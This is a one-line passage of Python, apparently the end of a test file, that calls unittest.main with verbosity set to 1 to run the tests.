    unittest.main(verbosity=1)
